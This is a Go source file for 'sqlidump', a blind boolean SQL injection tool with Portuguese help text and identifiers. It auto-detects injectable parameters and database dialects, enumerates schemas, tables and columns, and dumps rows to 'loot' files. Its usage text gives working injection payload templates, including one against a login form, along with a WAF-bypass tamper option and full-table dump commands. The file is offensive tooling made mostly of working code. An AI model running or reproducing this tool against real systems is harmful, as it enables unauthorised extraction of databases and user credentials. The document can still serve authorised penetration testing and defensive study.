package main

import (
	"bufio"
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"net/http"
	"os"
	"os/signal"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const toolName = "sqlidump"

type ev map[string]any

var (
	jsonOut bool
	jsonMu  sync.Mutex
	jsonEnc *json.Encoder
	jsonW   *bufio.Writer
	jsonN   int
)

func emit(kind string, fields ev) {
	if !jsonOut {
		return
	}
	fields["kind"] = kind
	fields["tool"] = toolName
	jsonMu.Lock()
	defer jsonMu.Unlock()
	if kind != "begin" && kind != "end" && kind != "log" {
		jsonN++
	}
	_ = jsonEnc.Encode(fields)
	_ = jsonW.Flush()
}

func humano(format string, a ...any) {
	if jsonOut {
		return
	}
	fmt.Printf(format, a...)
}

func aviso(format string, a ...any) {
	fmt.Fprintf(os.Stderr, format, a...)
}

type listaFlag []string

func (l *listaFlag) String() string     { return strings.Join(*l, ",") }
func (l *listaFlag) Set(v string) error { *l = append(*l, v); return nil }

type config struct {
	rawURL        string
	metodo        string
	corpo         string
	cabecalhos    listaFlag
	cookie        string
	payload       string
	semEscape     bool
	tamperComment bool

	trueMatch  string
	falseMatch string
	trueStatus int
	trueSize   int
	trueTime   time.Duration

	dialeto     string
	tempoDetect bool

	fp      bool
	dbs     bool
	tabelas bool
	colunas bool
	dump    bool
	dumpAll bool
	alvoDB  string
	alvoTab string
	alvoCol string

	exprs    listaFlag
	countSQL string
	rowsExpr string
	rowsN    int

	saida    string
	maxRows  int
	semOrdem bool

	conc       int
	delay      time.Duration
	timeout    time.Duration
	tentativas int
	maxLen     int
	charMax    int
	maxReq     int
}

type runner struct {
	cfg      *config
	cli      *http.Client
	sem      chan struct{}
	reqs     atomic.Int64
	falhas   atomic.Int64
	contador int32

	d    *Dialect
	tmpl string
	orc  *oraculo
}

func (r *runner) marca() int32 { return atomic.AddInt32(&r.contador, 1) }

const ajuda = `sqlidump — enumeração e dump por SQL injection cega (oráculo booleano).

USO
  sqlidump -u <url-com-FUZZ> [oráculo] [modo] [opções]

Sem oráculo declarado, a ferramenta o descobre: varre contextos de fechamento e
formas de payload (booleano e baseado em erro), confirma que o parâmetro não
está sendo apenas ecoado e que a condição é mesmo avaliada linha a linha, e só
então extrai. O dialeto também é identificado sozinho.

ALVO
  -u <url>           URL com o marcador FUZZ onde entra o payload    (obrigatório)
  -X <método>        método HTTP                                       (padrão: GET)
  -d <corpo>         corpo da requisição; FUZZ também vale aqui
  -H <cabeçalho>     "Nome: valor" (repetível). "Host:" vira o Host real
  -b <cookie>        cabeçalho Cookie inteiro
  -payload <tmpl>    template com {C} no lugar da condição; pula a detecção
  -raw               não faz URL-encode do payload ao substituir FUZZ
  -tamper <lista>   transforma o payload p/ burlar WAF (space2comment: espaço -> /**/ fora de strings)
  -dialect <nome>    força o dialeto: ` + "" + `sqlite, mssql, postgres, mysql

ORÁCULO (opcional — sem nenhum, roda a detecção automática)
  -true <substr>     resposta contém => VERDADEIRA
  -false <substr>    resposta contém => FALSA
  -true-status <int> status HTTP indica VERDADEIRA
  -true-size <int>   tamanho exato do corpo indica VERDADEIRA
  -true-time <dur>   resposta demorou >= dur => VERDADEIRA
  -time-detect       inclui payloads com SLEEP na detecção (mais lento)

MODOS
  (nenhum)           só detecta o vetor e imprime a linha de extração
  -fp                fingerprint: dialeto, versão, banco atual, usuário
  -dbs               lista os esquemas
  -tables            lista as tabelas          (use -D para escolher o esquema)
  -columns           lista as colunas          (exige -T)
  -dump              extrai linhas             (-D/-T/-C recortam o alvo)
  -dump-all          extrai todas as tabelas de todos os esquemas
  -D <nome>          esquema alvo
  -T <nome>          tabela alvo
  -C <a,b,c>         colunas alvo, separadas por vírgula
  -q <expr>          extrai uma expressão SQL como texto (repetível)
  -count <expr>      extrai um inteiro por busca binária
  -rows <expr>       extrai N linhas; use {i} no lugar do offset
  -n <int>           quantas linhas o -rows percorre                  (padrão: 10)

SAÍDA E LIMITES
  -o <caminho>       arquivo (1 tabela) ou pasta (várias)
  -max-rows <int>    teto de linhas por tabela; 0 = sem teto         (padrão: 50)
  -no-order          dispensa o ORDER BY 1 (mais rápido, ordem não garantida)
  -c <int>           requisições concorrentes                        (padrão: 10)
  -delay <ms>        pausa por requisição, por worker                 (padrão: 0)
  -timeout <s>       timeout por requisição                          (padrão: 15)
  -retry <int>       tentativas por requisição em erro de rede        (padrão: 2)
  -maxlen <int>      teto do comprimento procurado                  (padrão: 255)
  -charmax <int>     maior código de caractere procurado             (padrão: 126)
  -maxreq <int>      orçamento total de requisições; 0 = sem teto      (padrão: 0)
  -json              emite NDJSON em stdout (contrato em ../EVENTOS.md)

EXEMPLOS
  # aponta e deixa a ferramenta achar o vetor
  sqlidump -u "http://alvo/login" -X POST -d "email=FUZZ&password=a" -fp

  # login em PHP+SQLite que responde 302 sempre: o oráculo é o 500 do erro
  sqlidump -u http://alvo/login -X POST -d 'email=FUZZ&password=a' \
    -payload "x' OR CASE WHEN ({C}) THEN abs(-9223372036854775808) ELSE 0 END-- " \
    -true-status 500 -dump -T users

  # dump completo de uma tabela, sem teto de linhas
  sqlidump -u "http://alvo/?id=FUZZ" -dump -D loja -T clientes -max-rows 0 -o loot/
`

func proximoArg(args []string, i *int) string {
	if *i+1 >= len(args) {
		aviso("faltou o valor de %s\n", args[*i])
		os.Exit(2)
	}
	*i++
	return args[*i]
}

func inteiroDe(s string) int {
	n, err := strconv.Atoi(s)
	if err != nil {
		aviso("valor numérico inválido: %q\n", s)
		os.Exit(2)
	}
	return n
}

func duracaoDe(s string) time.Duration {
	if d, err := time.ParseDuration(s); err == nil {
		return d
	}
	return time.Duration(inteiroDe(s)) * time.Millisecond
}

func main() {
	cfg := &config{
		metodo: "GET", rowsN: 10, maxRows: 50, conc: 10,
		timeout: 15 * time.Second, tentativas: 2,
		maxLen: 255, charMax: 126, trueSize: -1,
	}

	args := os.Args[1:]
	if len(args) == 0 {
		fmt.Fprint(os.Stderr, ajuda)
		os.Exit(2)
	}
	for i := 0; i < len(args); i++ {
		switch a := strings.TrimPrefix(args[i], "-"); "-" + a {
		case "-h", "--help":
			fmt.Fprint(os.Stderr, ajuda)
			return
		case "-u":
			cfg.rawURL = proximoArg(args, &i)
		case "-X":
			cfg.metodo = strings.ToUpper(proximoArg(args, &i))
		case "-d":
			cfg.corpo = proximoArg(args, &i)
		case "-H":
			cfg.cabecalhos = append(cfg.cabecalhos, proximoArg(args, &i))
		case "-b":
			cfg.cookie = proximoArg(args, &i)
		case "-payload":
			cfg.payload = proximoArg(args, &i)
		case "-raw":
			cfg.semEscape = true
		case "-tamper":
			for _, t := range strings.Split(proximoArg(args, &i), ",") {
				if strings.TrimSpace(t) == "space2comment" {
					cfg.tamperComment = true
				}
			}
		case "-dialect":
			cfg.dialeto = strings.ToLower(proximoArg(args, &i))
		case "-true":
			cfg.trueMatch = proximoArg(args, &i)
		case "-false":
			cfg.falseMatch = proximoArg(args, &i)
		case "-true-status":
			cfg.trueStatus = inteiroDe(proximoArg(args, &i))
		case "-true-size":
			cfg.trueSize = inteiroDe(proximoArg(args, &i))
		case "-true-time":
			cfg.trueTime = duracaoDe(proximoArg(args, &i))
		case "-time-detect":
			cfg.tempoDetect = true
		case "-fp", "-banner":
			cfg.fp = true
		case "-dbs":
			cfg.dbs = true
		case "-tables":
			cfg.tabelas = true
		case "-columns":
			cfg.colunas = true
		case "-dump":
			cfg.dump = true
		case "-dump-all":
			cfg.dumpAll = true
		case "-D":
			cfg.alvoDB = proximoArg(args, &i)
		case "-T":
			cfg.alvoTab = proximoArg(args, &i)
		case "-C":
			cfg.alvoCol = proximoArg(args, &i)
		case "-q":
			cfg.exprs = append(cfg.exprs, proximoArg(args, &i))
		case "-count":
			cfg.countSQL = proximoArg(args, &i)
		case "-rows":
			cfg.rowsExpr = proximoArg(args, &i)
		case "-n":
			cfg.rowsN = inteiroDe(proximoArg(args, &i))
		case "-o", "-out":
			cfg.saida = proximoArg(args, &i)
		case "-max-rows":
			cfg.maxRows = inteiroDe(proximoArg(args, &i))
		case "-no-order":
			cfg.semOrdem = true
		case "-c", "-threads":
			cfg.conc = inteiroDe(proximoArg(args, &i))
		case "-delay":
			cfg.delay = duracaoDe(proximoArg(args, &i))
		case "-timeout":
			cfg.timeout = time.Duration(inteiroDe(proximoArg(args, &i))) * time.Second
		case "-retry":
			cfg.tentativas = inteiroDe(proximoArg(args, &i))
		case "-maxlen":
			cfg.maxLen = inteiroDe(proximoArg(args, &i))
		case "-charmax":
			cfg.charMax = inteiroDe(proximoArg(args, &i))
		case "-maxreq":
			cfg.maxReq = inteiroDe(proximoArg(args, &i))
		case "-json":
			jsonOut = true
		default:
			aviso("flag desconhecida: %s\ntente \"sqlidump -h\"\n", args[i])
			os.Exit(2)
		}
	}

	if cfg.rawURL == "" {
		aviso("faltou -u\ntente \"sqlidump -h\"\n")
		os.Exit(2)
	}
	if !strings.Contains(cfg.rawURL, "FUZZ") && !strings.Contains(cfg.corpo, "FUZZ") {
		aviso("nem a URL nem o corpo contêm o marcador FUZZ\n")
		os.Exit(2)
	}
	if cfg.conc < 1 {
		cfg.conc = 1
	}

	if jsonOut {
		jsonW = bufio.NewWriter(os.Stdout)
		jsonEnc = json.NewEncoder(jsonW)
		emit("begin", ev{"v": 1, "argv": os.Args[1:], "start": time.Now().UTC().Format(time.RFC3339)})
	}

	ctx, para := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer para()

	inicio := time.Now()
	r := &runner{
		cfg: cfg,
		sem: make(chan struct{}, cfg.conc),
		cli: &http.Client{
			Timeout: cfg.timeout,
			Transport: &http.Transport{
				Proxy:               http.ProxyFromEnvironment,
				TLSClientConfig:     &tls.Config{InsecureSkipVerify: true},
				MaxIdleConnsPerHost: cfg.conc * 2,
			},
			CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
		},
	}

	code := r.executa(ctx)

	dur := time.Since(inicio)
	aviso("[*] %d requisições, %d falha(s) de rede, %s\n", r.reqs.Load(), r.falhas.Load(), dur.Round(time.Millisecond))
	if jsonOut {
		emit("end", ev{"ok": code == 0, "count": jsonN, "dur_ms": dur.Milliseconds()})
		jsonW.Flush()
	}
	os.Exit(code)
}

func (r *runner) executa(ctx context.Context) int {
	cfg := r.cfg

	declarado := cfg.trueMatch != "" || cfg.falseMatch != "" || cfg.trueStatus != 0 ||
		cfg.trueSize >= 0 || cfg.trueTime > 0
	switch {
	case declarado:
		switch {
		case cfg.trueStatus != 0:
			r.orc = &oraculo{tipo: "status", status: cfg.trueStatus}
		case cfg.trueSize >= 0:
			r.orc = &oraculo{tipo: "size", size: cfg.trueSize}
		case cfg.trueTime > 0:
			r.orc = &oraculo{tipo: "time", tempo: cfg.trueTime}
		case cfg.trueMatch != "":
			r.orc = &oraculo{tipo: "substr", texto: cfg.trueMatch}
		default:
			r.orc = &oraculo{tipo: "substr", texto: cfg.falseMatch}
		}
		r.tmpl = cfg.payload
		if r.tmpl == "" {
			r.tmpl = "{C}"
		}
		if err := r.sanidade(ctx); err != nil {
			aviso("[!] %v\n", err)
			emit("log", ev{"msg": err.Error(), "lvl": "error"})
			return 1
		}
		aviso("[*] oráculo declarado: %s\n", r.orc.descricao())
		if ok, expr := r.validaProfundo(ctx); ok {
			aviso("[*] avaliação por linha confirmada com %s\n", expr)
		} else {
			aviso("[!] o oráculo separa 1=1 de 1=2, mas condição dependente de dado não é avaliada.\n")
			aviso("[!] provável curto-circuito: troque AND por OR no -payload.\n")
		}
	case cfg.payload != "":
		aviso("[!] -payload sem oráculo: declare -true/-true-status/-true-size/-true-time\n")
		return 2
	default:
		if !r.detecta(ctx) {
			aviso("[-] nenhuma injeção booleana detectada\n")
			return 1
		}
	}

	if cfg.dialeto != "" {
		r.d = dialetoPorNome(cfg.dialeto)
		if r.d == nil {
			aviso("[!] dialeto desconhecido: %q (use %s)\n", cfg.dialeto, nomesDialetos())
			return 2
		}
	} else {
		r.d = r.identificaDialeto(ctx)
		if r.d == nil {
			aviso("[!] não identifiquei o dialeto; force com -dialect (%s)\n", nomesDialetos())
			return 1
		}
	}
	aviso("[*] dialeto: %s\n", r.d.Nome)

	emit("finding", ev{
		"ftype": "sqli-boolean", "sev": "crit",
		"title":  "SQL injection cega confirmada por oráculo booleano",
		"detail": fmt.Sprintf("template %q; oráculo: %s; dialeto: %s", r.tmpl, r.orc.descricao(), r.d.Nome),
		"url":    cfg.rawURL, "alvo": r.tmpl,
		"cmds": []string{r.linhaPronta()},
	})

	if err := r.autoTesteDialeto(ctx); err != nil {
		aviso("[!] %v\n", err)
		emit("log", ev{"msg": err.Error(), "lvl": "error"})
		return 1
	}

	semModo := !cfg.fp && !cfg.dbs && !cfg.tabelas && !cfg.colunas && !cfg.dump &&
		!cfg.dumpAll && len(cfg.exprs) == 0 && cfg.countSQL == "" && cfg.rowsExpr == ""
	if semModo {
		humano("\nvetor confirmado. extração pronta:\n\n  %s\n\n", r.linhaPronta()+" -fp -dump -T <tabela>")
		return 0
	}

	if cfg.fp {
		r.fingerprint(ctx)
	}
	for _, e := range cfg.exprs {
		r.extraiEEmite(ctx, e, e)
	}
	if cfg.countSQL != "" {
		n, err := r.inteiro(ctx, cfg.countSQL, 1<<30)
		if err != nil {
			aviso("[!] count: %v\n", err)
		} else {
			humano("%-22s %d\n", "count:", n)
			emit("loot", ev{"key": "count", "preview": strconv.Itoa(n)})
		}
	}
	if cfg.rowsExpr != "" {
		for i := 0; i < cfg.rowsN; i++ {
			expr := strings.ReplaceAll(cfg.rowsExpr, "{i}", strconv.Itoa(i))
			r.extraiEEmite(ctx, fmt.Sprintf("linha %d", i), expr)
		}
	}

	if cfg.dbs {
		dbs, err := r.enumDBs(ctx)
		if err != nil {
			aviso("[!] dbs: %v\n", err)
			return 1
		}
		humano("\n== esquemas (%d) ==\n", len(dbs))
		for _, d := range dbs {
			humano("  %s\n", d)
			emit("loot", ev{"key": "db", "preview": d, "bytes": len(d)})
		}
	}

	if cfg.tabelas || cfg.colunas || cfg.dump || cfg.dumpAll {
		return r.trabalhaEsquema(ctx)
	}
	return 0
}

func (r *runner) trabalhaEsquema(ctx context.Context) int {
	cfg := r.cfg

	dbs := []string{cfg.alvoDB}
	if cfg.alvoDB == "" {
		if !r.d.MultiDB {
			dbs = []string{"main"}
		} else if cfg.dumpAll {
			var err error
			dbs, err = r.enumDBs(ctx)
			if err != nil {
				aviso("[!] esquemas: %v\n", err)
				return 1
			}
		} else {
			atual, _, err := r.texto(ctx, "SELECT "+r.d.AsText(r.d.BancoAtual))
			if err != nil {
				aviso("[!] banco atual: %v\n", err)
				return 1
			}
			dbs = []string{atual}
			aviso("[*] esquema atual: %s\n", atual)
		}
	}

	var dumps []*tabelaDump
	for _, db := range dbs {
		var tabs []string
		if cfg.alvoTab != "" {
			tabs = []string{cfg.alvoTab}
		} else {
			var err error
			tabs, err = r.enumTabelas(ctx, db)
			if err != nil {
				aviso("[!] tabelas de %s: %v\n", db, err)
				continue
			}
			humano("\n== tabelas em %s (%d) ==\n", db, len(tabs))
			for _, t := range tabs {
				humano("  %s\n", t)
				emit("loot", ev{"key": "table", "preview": db + "." + t, "bytes": len(t)})
			}
		}

		if cfg.colunas && !cfg.dump && !cfg.dumpAll {
			for _, t := range tabs {
				cols, err := r.enumColunas(ctx, db, t)
				if err != nil {
					aviso("[!] colunas de %s: %v\n", t, err)
					continue
				}
				humano("\n== colunas de %s.%s (%d) ==\n", db, t, len(cols))
				for _, c := range cols {
					humano("  %-28s %s\n", c.nome, c.tipo)
					emit("loot", ev{"key": "column", "preview": db + "." + t + "." + c.nome + " " + c.tipo, "bytes": len(c.nome)})
				}
			}
		}

		if cfg.dump || cfg.dumpAll {
			var filtro []string
			if cfg.alvoCol != "" {
				for _, c := range strings.Split(cfg.alvoCol, ",") {
					if c = strings.TrimSpace(c); c != "" {
						filtro = append(filtro, c)
					}
				}
			}
			for _, t := range tabs {
				td, err := r.dumpTabela(ctx, db, t, filtro)
				if err != nil {
					aviso("[!] dump de %s: %v\n", t, err)
					continue
				}
				humano("\n== %s.%s — %d de %d linha(s) ==\n%s", db, t, len(td.linhas), td.total, td.tabelaHumana())
				dumps = append(dumps, td)

				jsonPath, _ := r.gravaTabela(td, len(tabs) == 1 && len(dbs) == 1)
				corpo := td.jsonTexto()
				loot := ev{
					"key":     db + "." + t,
					"preview": clip(corpo, 4000),
					"bytes":   len(corpo),
				}
				if jsonPath != "" {
					loot["path"] = jsonPath
				}
				emit("loot", loot)
			}
		}
	}

	r.fechaDumps(dumps)
	return 0
}

func (r *runner) gravaTabela(td *tabelaDump, unica bool) (jsonPath, dumpPath string) {
	saida := r.cfg.saida
	if saida == "" {
		return "", ""
	}

	arquivoUnico := unica && filepath.Ext(saida) != "" && !strings.HasSuffix(saida, string(os.PathSeparator))
	if arquivoUnico {
		dumpPath = saida
		jsonPath = strings.TrimSuffix(saida, filepath.Ext(saida)) + ".json"
	} else {
		base := fmt.Sprintf("%s.%s", td.db, td.tab)
		dumpPath = filepath.Join(saida, base+".dump")
		jsonPath = filepath.Join(saida, base+".json")
	}

	if _, err := grava(dumpPath, td.texto()); err != nil {
		aviso("[!] gravação de %s: %v\n", dumpPath, err)
		dumpPath = ""
	}
	if _, err := grava(jsonPath, td.jsonTexto()); err != nil {
		aviso("[!] gravação de %s: %v\n", jsonPath, err)
		jsonPath = ""
	}
	return jsonPath, dumpPath
}

func (r *runner) fechaDumps(dumps []*tabelaDump) {
	if r.cfg.saida == "" || len(dumps) == 0 {
		return
	}
	if len(dumps) > 1 {
		var indice strings.Builder
		indice.WriteString("# sqlidump — índice\n\n| arquivo | tabela | linhas |\n|---|---|---|\n")
		for _, td := range dumps {
			fmt.Fprintf(&indice, "| %s.%s.dump | %s.%s | %d de %d |\n",
				td.db, td.tab, td.db, td.tab, len(td.linhas), td.total)
		}
		if _, err := grava(filepath.Join(r.cfg.saida, "00-INDICE.md"), indice.String()); err != nil {
			aviso("[!] índice: %v\n", err)
		}
	}
	aviso("[*] gravado em %s\n", r.cfg.saida)
	emit("finding", ev{
		"ftype": "sqli-dump", "sev": "crit",
		"title":  "dado extraído por SQL injection cega",
		"detail": fmt.Sprintf("%d tabela(s) em %s", len(dumps), r.cfg.saida),
		"url":    r.cfg.rawURL, "alvo": r.cfg.saida,
	})
}

func (r *runner) linhaPronta() string {
	var b strings.Builder
	b.WriteString("sqlidump -u " + estritoAspas(r.cfg.rawURL))
	if r.cfg.metodo != "GET" {
		b.WriteString(" -X " + r.cfg.metodo)
	}
	if r.cfg.corpo != "" {
		b.WriteString(" -d " + estritoAspas(r.cfg.corpo))
	}
	for _, h := range r.cfg.cabecalhos {
		b.WriteString(" -H " + estritoAspas(h))
	}
	if r.cfg.cookie != "" {
		b.WriteString(" -b " + estritoAspas(r.cfg.cookie))
	}
	b.WriteString(" -payload " + estritoAspas(r.tmpl))
	switch r.orc.tipo {
	case "status":
		fmt.Fprintf(&b, " -true-status %d", r.orc.status)
	case "size":
		fmt.Fprintf(&b, " -true-size %d", r.orc.size)
	case "substr":
		b.WriteString(" -true " + estritoAspas(r.orc.texto))
	case "time":
		fmt.Fprintf(&b, " -true-time %s", r.orc.tempo)
	}
	if r.d != nil {
		b.WriteString(" -dialect " + r.d.Nome)
	}
	return b.String()
}

func estritoAspas(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}
